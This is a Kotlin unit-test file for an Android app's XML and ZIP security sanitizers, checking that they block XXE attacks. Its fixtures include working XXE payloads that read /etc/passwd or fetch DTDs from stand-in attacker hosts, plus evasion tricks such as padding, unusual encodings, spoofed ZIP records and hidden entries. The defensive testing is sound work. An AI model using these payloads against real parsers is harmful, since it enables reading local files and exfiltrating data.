/*
 * Copyright (C) 2026 Hleb Kukleuski <hlebkukleuskiprojectssupport@gmail.com>
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program. If not, see <https://gnu.org>.
 */

package me.hlebkukleuski.fullfilestudio.core.security

import android.os.ParcelFileDescriptor
import java.io.ByteArrayOutputStream
import java.io.FileOutputStream
import java.nio.ByteBuffer
import java.nio.charset.Charset
import java.nio.charset.StandardCharsets
import java.util.Random
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import me.hlebkukleuski.fullfilestudio.core.engine.DetectedFormat
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [35])
class XmlAndHeaderSecurityTest {

    @get:Rule
    val tempFolder = TemporaryFolder()

    @Test
    fun xmlSecurityParsesBenignDomAndRejectsDtdAndExternalEntitiesAcrossEncodingsAndArbitraryPadding() {
        val benign = "<materialx version=\"1.38\"><standard_surface name=\"Body\">Metal</standard_surface></materialx>"
            .toByteArray(StandardCharsets.UTF_8)
        val doc = XmlSecurity.parseSecureDom(benign)
        assertEquals("materialx", doc.documentElement.tagName)
        assertEquals("1.38", doc.documentElement.getAttribute("version"))

        val xxeUtf8 = """
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE materialx [
              <!ENTITY leak SYSTEM "file:///etc/passwd">
            ]>
            <materialx>&leak;</materialx>
        """.trimIndent().toByteArray(StandardCharsets.UTF_8)
        try {
            XmlSecurity.parseSecureDom(xxeUtf8)
            fail("Expected SecurityException for UTF-8 XXE DOCTYPE")
        } catch (expected: SecurityException) {
            assertTrue(expected.message?.contains("XXE") == true || expected.message?.contains("DTD") == true)
        }

        val xxeUtf16Le = byteArrayOf(0xFF.toByte(), 0xFE.toByte()) +
            "<!DOCTYPE COLLADA [<!ENTITY xxe SYSTEM \"http://attacker.invalid/pwn\">]><COLLADA/>"
                .toByteArray(StandardCharsets.UTF_16LE)
        try {
            XmlSecurity.parseSecureDom(xxeUtf16Le)
            fail("Expected SecurityException for UTF-16LE XXE DOCTYPE")
        } catch (expected: SecurityException) {
            assertTrue(expected.message!!.isNotBlank())
        }

        /* Stateful FSA must catch <!ENTITY and <!DOCTYPE padded with > 20,000 spaces or comments */
        val wideSpaceEntity = ("<!DOCTYPE root [<!ENTITY xxe" + " ".repeat(24_000) + "SYSTEM \"file:///etc/passwd\">]><root/>")
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Stateful FSA must block <!ENTITY with 24 KB internal whitespace padding",
            XmlSecurity.containsDangerousXmlDeclarations(wideSpaceEntity)
        )
        try {
            XmlSecurity.parseSecureDom(wideSpaceEntity)
            fail("Expected SecurityException for whitespace-padded <!ENTITY>")
        } catch (_: SecurityException) {}

        val wideCommentDoctype = ("<!DOCTYPE root <!--" + "x".repeat(40_000) + "--> SYSTEM \"https://evil.invalid/ext.dtd\"><root/>")
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Stateful FSA must block <!DOCTYPE containing 40 KB internal comment before SYSTEM",
            XmlSecurity.containsDangerousXmlDeclarations(wideCommentDoctype)
        )

        /* UTF-32LE & UTF-32BE BOTH with BOM and WITHOUT BOM (Appendix F.1) */
        val utf32Le = Charset.forName("UTF-32LE")
        val utf32Be = Charset.forName("UTF-32BE")
        val payload = "<!DOCTYPE svg SYSTEM \"http://evil.invalid/xxe.dtd\"><svg/>"

        val bomUtf32Le = byteArrayOf(0xFF.toByte(), 0xFE.toByte(), 0x00, 0x00) + payload.toByteArray(utf32Le)
        val noBomUtf32Le = payload.toByteArray(utf32Le)
        val bomUtf32Be = byteArrayOf(0x00, 0x00, 0xFE.toByte(), 0xFF.toByte()) + payload.toByteArray(utf32Be)
        val noBomUtf32Be = payload.toByteArray(utf32Be)
        val noBomUtf16Le = payload.toByteArray(StandardCharsets.UTF_16LE)
        val noBomUtf16Be = payload.toByteArray(StandardCharsets.UTF_16BE)

        assertTrue("Must detect BOM UTF-32LE XXE", XmlSecurity.containsDangerousXmlDeclarations(bomUtf32Le))
        assertTrue("Must detect BOM-less UTF-32LE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf32Le))
        assertTrue("Must detect BOM UTF-32BE XXE", XmlSecurity.containsDangerousXmlDeclarations(bomUtf32Be))
        assertTrue("Must detect BOM-less UTF-32BE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf32Be))
        assertTrue("Must detect BOM-less UTF-16LE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf16Le))
        assertTrue("Must detect BOM-less UTF-16BE XXE", XmlSecurity.containsDangerousXmlDeclarations(noBomUtf16Be))

        /* XML 1.0 §4.5 numeric character reference bypasses inside <!ENTITY> & <!DOCTYPE> + relative SYSTEM DTD */
        val charRefBillionLaughs = """<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "x"><!ENTITY b "&#x26;a;&#38;a;">]><svg/>"""
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must block &#x26; / &#38; recursive entity expansion", XmlSecurity.containsDangerousXmlDeclarations(charRefBillionLaughs))

        val charRefParamEntity = """<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "&#x25;pe;">]><svg/>"""
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must block &#x25; parameter entity reference", XmlSecurity.containsDangerousXmlDeclarations(charRefParamEntity))

        val charRefObfuscatedUri = """<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [<!ENTITY a "&#x66;ile:///etc/passwd">]><svg/>"""
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must block &#x66;ile: URI obfuscation", XmlSecurity.containsDangerousXmlDeclarations(charRefObfuscatedUri))

        val relativeSystemDtd = "<!DOCTYPE root SYSTEM \"secret.dtd\"><root/>".toByteArray(StandardCharsets.UTF_8)
        assertTrue("Must reject relative SYSTEM DTD", XmlSecurity.containsDangerousXmlDeclarations(relativeSystemDtd))

        /* parseSecureDom nextToken() must preserve built-in entities & CDATA while rejecting DOCTYPE */
        val cdataAndPredefined = "<doc attr=\"a&amp;b\">Hello &lt;world&gt; <![CDATA[<raw>&tag</raw>]]> &#x41;</doc>"
            .toByteArray(StandardCharsets.UTF_8)
        val parsedDoc = XmlSecurity.parseSecureDom(cdataAndPredefined)
        assertEquals("a&b", parsedDoc.documentElement.getAttribute("attr"))
        assertEquals("Hello <world> <raw>&tag</raw> A", parsedDoc.documentElement.textContent)

        /* Prolog scanner must stop as soon as <root> opens without scanning multi-MB body */
        val scanner = XmlSecurity.StreamingDeclarationScanner(allowCatalogPublicDoctype = false)
        val prologAndRoot = "<?xml version=\"1.0\"?><!-- ok --><worksheet><row>data</row>".toByteArray(StandardCharsets.UTF_8)
        assertFalse(scanner.feedBytes(prologAndRoot))
        assertTrue("Scanner must mark rootElementReached upon entering <worksheet>", scanner.rootElementReached)

        /* Non-ASCII Unicode root element (<книга>) + CDATA + attributes must parse cleanly in both DOM and PullParser */
        val cyrillicCdataXml = "<?xml version=\"1.0\" encoding=\"UTF-8\"?><книга раздел=\"наука&amp;техника\"><![CDATA[Текст с <тегами> и <!ENTITY ignored>]]></книга>"
            .toByteArray(StandardCharsets.UTF_8)
        assertFalse(
            "Valid UTF-8 XML with Cyrillic root element and CDATA must never be flagged as dangerous",
            XmlSecurity.containsDangerousXmlDeclarations(cyrillicCdataXml, allowCatalogPublicDoctype = false)
        )
        val cyrillicDom = XmlSecurity.parseSecureDom(cyrillicCdataXml)
        assertEquals("книга", cyrillicDom.documentElement.tagName)
        assertEquals("наука&техника", cyrillicDom.documentElement.getAttribute("раздел"))
        assertEquals("Текст с <тегами> и <!ENTITY ignored>", cyrillicDom.documentElement.textContent)

        val pull = XmlSecurity.openSecurePullParser(cyrillicCdataXml, "UTF-8", namespaceAware = true)
        var sawStart = false
        var textAccum = ""
        var ev = pull.eventType
        while (ev != org.xmlpull.v1.XmlPullParser.END_DOCUMENT) {
            if (ev == org.xmlpull.v1.XmlPullParser.START_TAG && pull.name == "книга") sawStart = true
            if (ev == org.xmlpull.v1.XmlPullParser.TEXT) textAccum += pull.text.orEmpty()
            ev = pull.next()
        }
        assertTrue(sawStart)
        assertEquals("Текст с <тегами> и <!ENTITY ignored>", textAccum)
    }

    @Test
    fun maliciousHeaderSanitizerScansBeyond96EntriesAndBeyond32KbEntryPrefixInCentralDirectory() {
        val evilZipBytes = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("scene.dae"))
                zos.write(
                    """
                    <?xml version="1.0"?>
                    <!DOCTYPE COLLADA [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>
                    <COLLADA>&xxe;</COLLADA>
                    """.trimIndent().toByteArray(StandardCharsets.UTF_8)
                )
                zos.closeEntry()
            }
        }.toByteArray()

        val evilReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(evilZipBytes), DetectedFormat.DOCX)
        assertFalse("Deflated XML XXE inside ZIP must be blocked", evilReport.isSafe)

        /* Build an .xlsx with 120 clean worksheets followed by worksheet #121 containing 64 KB comment before XXE */
        val manySheetsXlsx = tempFolder.newFile("many_sheets_xxe.xlsx")
        val randomBanner = ByteArray(72_000).also { Random(42L).nextBytes(it) }
        ZipOutputStream(FileOutputStream(manySheetsXlsx)).use { zos ->
            zos.putNextEntry(ZipEntry("xl/media/banner.bin"))
            zos.write(randomBanner)
            zos.closeEntry()

            for (sheetIdx in 1..120) {
                zos.putNextEntry(ZipEntry("xl/worksheets/sheet$sheetIdx.xml"))
                zos.write("<worksheet><sheetData><row r=\"1\"><c r=\"A1\"><v>$sheetIdx</v></c></row></sheetData></worksheet>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }

            zos.putNextEntry(ZipEntry("xl/worksheets/sheet121.xml"))
            val deepComment = "<?xml version=\"1.0\"?><!--" + "pad_".repeat(18_000) + "-->"
            val xxeTail = "<!DOCTYPE worksheet [<!ENTITY secret SYSTEM \"file:///data/system/packages.xml\">]><worksheet>&secret;</worksheet>"
            zos.write((deepComment + xxeTail).toByteArray(StandardCharsets.UTF_8))
            zos.closeEntry()
        }

        ParcelFileDescriptor.open(manySheetsXlsx, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val header4k = ByteBuffer.wrap(manySheetsXlsx.inputStream().use { it.readNBytes(4096) })
            val deepReport = MaliciousHeaderSanitizer.inspectDescriptor(
                pfd.fileDescriptor,
                header4k,
                DetectedFormat.XLSX
            )
            assertFalse(
                "Central Directory streaming scan must catch XXE in 121st XML entry after > 72 KB comment",
                deepReport.isSafe
            )
        }

        val cleanZipBytes = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("scene.dae"))
                zos.write("<COLLADA version=\"1.4.1\"><asset><!-- <!ENTITY ignored_in_comment> --></asset></COLLADA>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()

        val cleanReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(cleanZipBytes), DetectedFormat.DOCX)
        assertTrue("Clean compressed XML (including literal <!ENTITY inside XML comment) must pass", cleanReport.isSafe)
    }

    @Test
    fun xmlSecurityEnforcesCodepointSurrogatesControlCharsAndAllowsSupplementaryEmoji() {
        val surrogateDecl = "<!DOCTYPE svg [<!ENTITY x \"&#xD800;\"> SYSTEM \"http://evil.invalid/x.dtd\"]><svg/>"
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Invalid surrogate numeric char ref inside declaration must be blocked",
            XmlSecurity.containsDangerousXmlDeclarations(surrogateDecl)
        )

        val controlDecl = "<!DOCTYPE svg [<!ENTITY c \"&#x0B;\">]><svg/>"
            .toByteArray(StandardCharsets.UTF_8)
        assertTrue(
            "Invalid XML 1.0 control char ref &#x0B; must be rejected",
            XmlSecurity.containsDangerousXmlDeclarations(controlDecl)
        )

        val supplementaryXml = "<note>Valid supplementary emoji: &#x1F600;</note>"
            .toByteArray(StandardCharsets.UTF_8)
        assertFalse(XmlSecurity.containsDangerousXmlDeclarations(supplementaryXml))
        val parsed = XmlSecurity.parseSecureDom(supplementaryXml)
        assertEquals("Valid supplementary emoji: \uD83D\uDE00", parsed.documentElement.textContent)
    }

    @Test
    fun headerSanitizerScansHtmlInsideZipAndFallsBackToLfhStreamingWithoutCentralDirectory() {
        val htmlXxeZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("viewer/page.html"))
                zos.write("<!DOCTYPE html [<!ENTITY steal SYSTEM \"file:///etc/passwd\">]><html><body>&steal;</body></html>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()

        val htmlReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(htmlXxeZip), DetectedFormat.ZIP)
        assertFalse("ZIP HTML entry containing XXE ENTITY must be blocked", htmlReport.isSafe)

        val xmlXxeZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("word/document.xml"))
                zos.write("<!DOCTYPE doc [<!ENTITY leak SYSTEM \"http://attacker.invalid/d\">]><doc>&leak;</doc>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()

        // Strip Central Directory + EOCD signature ("PK\x01\x02") so LFH sequential fallback is exercised.
        var cdOffset = -1
        for (i in 0 until xmlXxeZip.size - 4) {
            if (xmlXxeZip[i] == 0x50.toByte() &&
                xmlXxeZip[i + 1] == 0x4B.toByte() &&
                xmlXxeZip[i + 2] == 0x01.toByte() &&
                xmlXxeZip[i + 3] == 0x02.toByte()
            ) {
                cdOffset = i
                break
            }
        }
        assertTrue("ZIP must contain Central Directory marker in test fixture", cdOffset > 0)
        val truncatedCdZip = xmlXxeZip.copyOfRange(0, cdOffset)
        val lfhReport = MaliciousHeaderSanitizer.inspect(ByteBuffer.wrap(truncatedCdZip), DetectedFormat.DOCX)
        assertFalse("LFH streaming fallback must still catch XXE when ZIP Central Directory is missing", lfhReport.isSafe)
    }

    @Test
    fun stage2SanitizerBlocksSpoofedEocdCommentUtf8BomAndLeadingCommentXxe() {
        // SEC-4 (a): Spoofed EOCD embedded inside a ZIP comment with cdOffset=0, cdSize=46 must NOT bypass scan
        val realZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("word/document.xml"))
                zos.write("<!DOCTYPE doc [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><doc>&xxe;</doc>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()
        // Append a spoofed 22-byte EOCD inside the real ZIP comment (updating real EOCD commentLen = 22)
        val fakeEocd = ByteArray(22).also { b ->
            b[0] = 0x50; b[1] = 0x4B; b[2] = 0x05; b[3] = 0x06
            b[12] = 46; b[16] = 0 // cdSize=46, cdOffset=0 (invalid PK\x01\x02 at 0), commentLen=0
        }
        val spoofedBytes = realZip.copyOf(realZip.size + fakeEocd.size)
        // Patch real EOCD commentLen (last 2 bytes of realZip) to 22 so real ZIP remains valid
        spoofedBytes[realZip.size - 2] = 22
        spoofedBytes[realZip.size - 1] = 0
        System.arraycopy(fakeEocd, 0, spoofedBytes, realZip.size, fakeEocd.size)
        val spoofFile = tempFolder.newFile("spoofed_eocd.docx").apply { writeBytes(spoofedBytes) }
        ParcelFileDescriptor.open(spoofFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(spoofedBytes.copyOfRange(0, minOf(4096, spoofedBytes.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.DOCX)
            assertFalse("Spoofed EOCD in ZIP comment must not bypass XXE detection", rep.isSafe)
        }

        // SEC-4 (b): UTF-8 BOM + > 1 KB leading XML comment before XXE in .dae / PLAINTEXT
        val bomCommentXxe = byteArrayOf(0xEF.toByte(), 0xBB.toByte(), 0xBF.toByte()) +
            ("<!-- " + "pad".repeat(400) + " --><!DOCTYPE COLLADA [<!ENTITY leak SYSTEM \"file:///etc/passwd\">]><COLLADA>&leak;</COLLADA>")
                .toByteArray(StandardCharsets.UTF_8)
        val daeFile = tempFolder.newFile("bom_comment.dae").apply { writeBytes(bomCommentXxe) }
        ParcelFileDescriptor.open(daeFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(bomCommentXxe.copyOfRange(0, minOf(4096, bomCommentXxe.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.UNKNOWN)
            assertFalse("UTF-8 BOM + long leading comment XXE must be caught by inspectDescriptor", rep.isSafe)
        }
    }

    @Test
    fun headerSanitizerBlocksDisguisedNonXmlNamedZipEntryAndPreambleSfxZipXxe() {
        // 1. Disguised .bin entry with matching CD & LFH name containing XML XXE payload
        val disguisedZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("data/payload.bin"))
                zos.write("<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY steal SYSTEM \"file:///etc/passwd\">]><x>&steal;</x>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()
        val disguisedFile = tempFolder.newFile("disguised_bin_xxe.zip").apply { writeBytes(disguisedZip) }
        ParcelFileDescriptor.open(disguisedFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(disguisedZip.copyOfRange(0, minOf(4096, disguisedZip.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.ZIP)
            assertFalse("Disguised .bin XML entry with XXE must be blocked in CD scan", rep.isSafe)
        }

        // 2. Benign binary .bin entry in ZIP must remain allowed
        val benignZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("assets/image.bin"))
                zos.write(byteArrayOf(0x89.toByte(), 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x01, 0x02))
                zos.closeEntry()
            }
        }.toByteArray()
        val benignFile = tempFolder.newFile("benign_bin.zip").apply { writeBytes(benignZip) }
        ParcelFileDescriptor.open(benignFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(benignZip.copyOfRange(0, minOf(4096, benignZip.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.ZIP)
            assertTrue("Benign binary .bin entry in ZIP must remain allowed", rep.isSafe)
        }

        // 3. Prepended-preamble (SFX) ZIP containing XXE in word/document.xml
        val innerZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("word/document.xml"))
                zos.write("<!DOCTYPE doc [<!ENTITY pwn SYSTEM \"file:///etc/passwd\">]><doc>&pwn;</doc>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()
        val sfxZip = "PREAMBLE_STUB_BYTES_12345".toByteArray(StandardCharsets.US_ASCII) + innerZip
        val sfxFile = tempFolder.newFile("sfx_xxe.docx").apply { writeBytes(sfxZip) }
        ParcelFileDescriptor.open(sfxFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(sfxZip.copyOfRange(0, minOf(4096, sfxZip.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.DOCX)
            assertFalse("Prepended-preamble SFX ZIP containing XXE must be blocked", rep.isSafe)
        }

        // 4. Disguised .bin entry padded with 600 leading spaces (> 512-byte peek window) before XXE must be blocked
        val paddedDisguisedZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("data/padded.bin"))
                zos.write((" ".repeat(600) + "<!DOCTYPE x [<!ENTITY steal SYSTEM \"file:///etc/passwd\">]><x>&steal;</x>").toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()
        val paddedFile = tempFolder.newFile("padded_disguised_xxe.zip").apply { writeBytes(paddedDisguisedZip) }
        ParcelFileDescriptor.open(paddedFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(paddedDisguisedZip.copyOfRange(0, minOf(4096, paddedDisguisedZip.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.ZIP)
            assertFalse("Whitespace-padded (>512B) disguised .bin XXE entry must be blocked", rep.isSafe)
        }

        // 5. Prepended-preamble SFX ZIP with a hidden LFH entry omitted from Central Directory must be caught via effectiveBaseOffset stream cross-check
        val hiddenLfhBytes = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("hidden.xml"))
                zos.write("<!DOCTYPE h [<!ENTITY pwn SYSTEM \"file:///etc/passwd\">]><h>&pwn;</h>".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()
        // Extract just the LFH+data portion (before CD PK\x01\x02) of hiddenLfhBytes
        var hiddenCdPos = -1
        for (i in 0 until hiddenLfhBytes.size - 4) {
            if (hiddenLfhBytes[i] == 0x50.toByte() && hiddenLfhBytes[i + 1] == 0x4B.toByte() &&
                hiddenLfhBytes[i + 2] == 0x01.toByte() && hiddenLfhBytes[i + 3] == 0x02.toByte()
            ) {
                hiddenCdPos = i
                break
            }
        }
        assertTrue(hiddenCdPos > 0)
        val hiddenLocalOnly = hiddenLfhBytes.copyOfRange(0, hiddenCdPos)
        val benignInnerZip = ByteArrayOutputStream().also { baos ->
            ZipOutputStream(baos).use { zos ->
                zos.putNextEntry(ZipEntry("ok.txt"))
                zos.write("hello".toByteArray(StandardCharsets.UTF_8))
                zos.closeEntry()
            }
        }.toByteArray()
        // Patch benignInnerZip's CD localHeaderOff and EOCD cdOffset by +hiddenLocalOnly.size so the ZIP's
        // base starts at hiddenLocalOnly (after SFX_STUB_HEADER), leaving hiddenLocalOnly omitted from CD!
        var bCdPos = -1
        var bEocdPos = -1
        for (i in 0 until benignInnerZip.size - 4) {
            if (bCdPos < 0 && benignInnerZip[i] == 0x50.toByte() && benignInnerZip[i + 1] == 0x4B.toByte() &&
                benignInnerZip[i + 2] == 0x01.toByte() && benignInnerZip[i + 3] == 0x02.toByte()
            ) bCdPos = i
            if (benignInnerZip[i] == 0x50.toByte() && benignInnerZip[i + 1] == 0x4B.toByte() &&
                benignInnerZip[i + 2] == 0x05.toByte() && benignInnerZip[i + 3] == 0x06.toByte()
            ) bEocdPos = i
        }
        assertTrue(bCdPos > 0 && bEocdPos > bCdPos)
        val patchedBenign = benignInnerZip.copyOf()
        val pbb = ByteBuffer.wrap(patchedBenign).order(java.nio.ByteOrder.LITTLE_ENDIAN)
        pbb.putInt(bCdPos + 42, pbb.getInt(bCdPos + 42) + hiddenLocalOnly.size)
        pbb.putInt(bEocdPos + 16, pbb.getInt(bEocdPos + 16) + hiddenLocalOnly.size)
        val sfxHiddenZip = "SFX_STUB_HEADER".toByteArray(StandardCharsets.US_ASCII) + hiddenLocalOnly + patchedBenign
        val sfxHiddenFile = tempFolder.newFile("sfx_hidden_lfh.zip").apply { writeBytes(sfxHiddenZip) }
        ParcelFileDescriptor.open(sfxHiddenFile, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(sfxHiddenZip.copyOfRange(0, minOf(4096, sfxHiddenZip.size)))
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.ZIP)
            assertFalse("SFX ZIP with hidden LFH entry omitted from CD must be blocked", rep.isSafe)
        }
    }

    @Test
    fun gzipXmlSanitizerAllowsCleanPayloadAndBlocksXxeBeforeRoot() {
        val cleanXml = ("<?xml version=\"1.0\"?><root>" + "ok ".repeat(10_000) + "</root>")
            .toByteArray(StandardCharsets.UTF_8)
        val cleanGz = tempFolder.newFile("clean.xml.gz")
        java.util.zip.GZIPOutputStream(FileOutputStream(cleanGz)).use { it.write(cleanXml) }
        ParcelFileDescriptor.open(cleanGz, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(cleanGz.inputStream().use { it.readNBytes(4096) })
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.UNKNOWN)
            assertTrue("Clean gzipped XML must pass", rep.isSafe)
        }

        val evilXml = """<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>"""
            .toByteArray(StandardCharsets.UTF_8)
        val evilGz = tempFolder.newFile("evil.xml.gz")
        java.util.zip.GZIPOutputStream(FileOutputStream(evilGz)).use { it.write(evilXml) }
        ParcelFileDescriptor.open(evilGz, ParcelFileDescriptor.MODE_READ_ONLY).use { pfd ->
            val hdr = ByteBuffer.wrap(evilGz.inputStream().use { it.readNBytes(4096) })
            val rep = MaliciousHeaderSanitizer.inspectDescriptor(pfd.fileDescriptor, hdr, DetectedFormat.UNKNOWN)
            assertFalse("Gzipped XML with XXE must be blocked", rep.isSafe)
        }
    }
}
